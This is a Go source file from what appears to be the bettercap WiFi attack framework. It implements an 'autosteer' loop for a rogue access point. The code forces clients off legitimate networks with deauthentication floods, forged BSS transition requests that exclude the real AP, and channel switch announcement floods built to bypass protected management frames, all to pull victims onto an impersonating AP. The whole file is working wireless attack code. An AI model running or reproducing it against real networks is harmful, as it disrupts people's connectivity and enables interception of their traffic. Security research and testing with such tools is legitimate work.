//go:build linux

package wifi

import (
	"net"
	"time"

	"github.com/bettercap/bettercap/v2/network"
)

// autosteerWants reports whether the given ESSID should be steered: the
// static target set (base + pool SSIDs), plus anything a client has
// directed-probed for — a directed probe means a nearby device has that
// network saved, so its real AP's clients are worth pushing to us.
func (mod *WiFiModule) autosteerWants(essid string) bool {
	if mod.rogue.autosteerTargets[essid] {
		return true
	}
	if mod.rogue.ap == nil {
		return false
	}
	for _, probed := range mod.rogue.ap.ProbedSSIDs() {
		if probed == essid {
			return true
		}
	}
	return false
}

// rogueAutosteerLoop periodically steers the clients of the real access
// points we impersonate onto the rogue. Clients already associated to us are
// skipped. The loop ends with the rogue; registration with mod.reads keeps
// pcap handle teardown ordered.
func (mod *WiFiModule) rogueAutosteerLoop() {
	mod.reads.Add(1)
	defer mod.reads.Done()

	next := time.Now()
	for mod.rogue.running.Load() {
		// poll the running flag instead of sleeping the whole period away:
		// module shutdown waits on us
		if time.Now().Before(next) {
			time.Sleep(200 * time.Millisecond)
			continue
		}
		next = time.Now().Add(20 * time.Second)
		ap := mod.rogue.ap
		if ap == nil || mod.rawTransport == nil {
			return
		}

		// clients already ours are never touched
		ours := make(map[string]bool)
		for _, cl := range ap.Clients() {
			ours[cl.MAC] = true
		}

		// while any client is mid-engagement (handshake, DHCP, first traffic),
		// skip the whole round: every steering burst moves the phy off our
		// channel and would eat that client's frames
		if ap.AnyClientEngaging(10 * time.Second) {
			mod.Debug("autosteer: a client is engaging us, skipping the round")
			continue
		}

		// while any SETTLED client is actually using us (associated with a
		// real data path, traffic in the window), skip the round too: the
		// burst would starve it of beacons and it would bounce. Attract when
		// idle, hold when occupied.
		if ap.AnyDataClientActive(10 * time.Second) {
			mod.Debug("autosteer: a connected client is using us, skipping the round")
			continue
		}

		ourBSSID := ap.BSSID().String()
		ourChannel := ap.Channel()
		for _, victim := range mod.Session.WiFi.List() {
			// a client that started engaging us mid-round (assoc, handshake,
			// DHCP) takes priority over the rest of the round: every burst
			// moves the phy off our channel and would eat its frames
			if ap.AnyClientEngaging(10 * time.Second) {
				mod.Debug("autosteer: a client engaged mid-round, aborting")
				break
			}
			if victim.BSSID() == ourBSSID || !mod.autosteerWants(victim.ESSID()) {
				continue
			}
			if victim.NumClients() == 0 {
				// no client list (recon window too short, or clients were
				// quiet): clients probing for this ESSID prove it has saved
				// devices nearby — flood CSA (client-independent) and, when
				// PMF is not in the way, a broadcast deauth
				pmf := ap.PMFCapableESSID(victim.ESSID())
				mod.Debug("autosteer: %s (%s) pmf=%v, no clients known, flooding", victim.ESSID(), victim.BSSID(), pmf)
				victimChannel := network.Dot11Freq2Chan(victim.Snapshot().Frequency)
				moved := false
				if victimChannel != ourChannel && mod.ibssShadow {
					if err := mod.joinIBSSShadow(victimChannel, nil); err == nil {
						moved = true
					}
				}
				if err := mod.rogueCSA(victim.BSSID()); err != nil {
					mod.Debug("autosteer CSA of %s failed: %v", victim.BSSID(), err)
				}
				if !pmf && !ap.AnyClientEngaging(10*time.Second) {
					if err := mod.rogueDeauth(net.HardwareAddr(network.BroadcastHw).String(), victim.BSSID()); err != nil {
						mod.Debug("autosteer broadcast deauth of %s failed: %v", victim.BSSID(), err)
					}
				}
				if moved {
					if err := mod.joinIBSSShadow(ourChannel, nil); err != nil {
						mod.Warning("autosteer: could not move back to channel %d: %v", ourChannel, err)
					}
				}
				continue
			}

			// frames only reach the victim's clients on its own channel:
			// move the shadow there for the round, and back home after
			victimChannel := network.Dot11Freq2Chan(victim.Snapshot().Frequency)
			moved := false
			if victimChannel != ourChannel && mod.ibssShadow {
				if err := mod.joinIBSSShadow(victimChannel, nil); err != nil {
					mod.Debug("autosteer: could not move to channel %d: %v", victimChannel, err)
				} else {
					moved = true
				}
			}

			victim.EachClient(func(mac string, _ *network.Station) {
				if ours[mac] {
					return
				}
				// a client already engaging us (auth/assoc/data in the last
				// 30s) must be left alone to complete: the steering floods
				// move the phy and would eat its frames mid-handshake
				if hw, err := net.ParseMAC(mac); err == nil {
					if last, known := ap.LastSeen(hw); known && time.Since(last) < 30*time.Second {
						return
					}
				}
				pmf := ap.PMFCapableESSID(victim.ESSID())
				mod.Debug("autosteer: %s (%s) pmf=%v client %s", victim.ESSID(), victim.BSSID(), pmf, mac)
				if pmf {
					// PMF-negotiated clients drop our unprotected deauth/BTM;
					// CSA beacons are never protected, so flood a channel switch
					// to us instead (WiSec'22: works on iOS/macOS too)
					if err := mod.rogueCSA(victim.BSSID()); err != nil {
						mod.Debug("autosteer CSA of %s failed: %v", victim.BSSID(), err)
					}
					return
				}
				// BTM first: it marks the real AP excluded and us as the only
				// preferred candidate; the deauth right after forces the
				// reselection to happen now.
				if err := mod.rogueBTM(mac, victim.BSSID()); err != nil {
					mod.Debug("autosteer BTM of %s from %s failed: %v", mac, victim.BSSID(), err)
				}
				if err := mod.rogueDeauth(mac, victim.BSSID()); err != nil {
					mod.Debug("autosteer deauth of %s from %s failed: %v", mac, victim.BSSID(), err)
				}
			})

			if moved {
				if err := mod.joinIBSSShadow(ourChannel, nil); err != nil {
					mod.Warning("autosteer: could not move back to channel %d: %v", ourChannel, err)
				}
			}
		}
	}
}
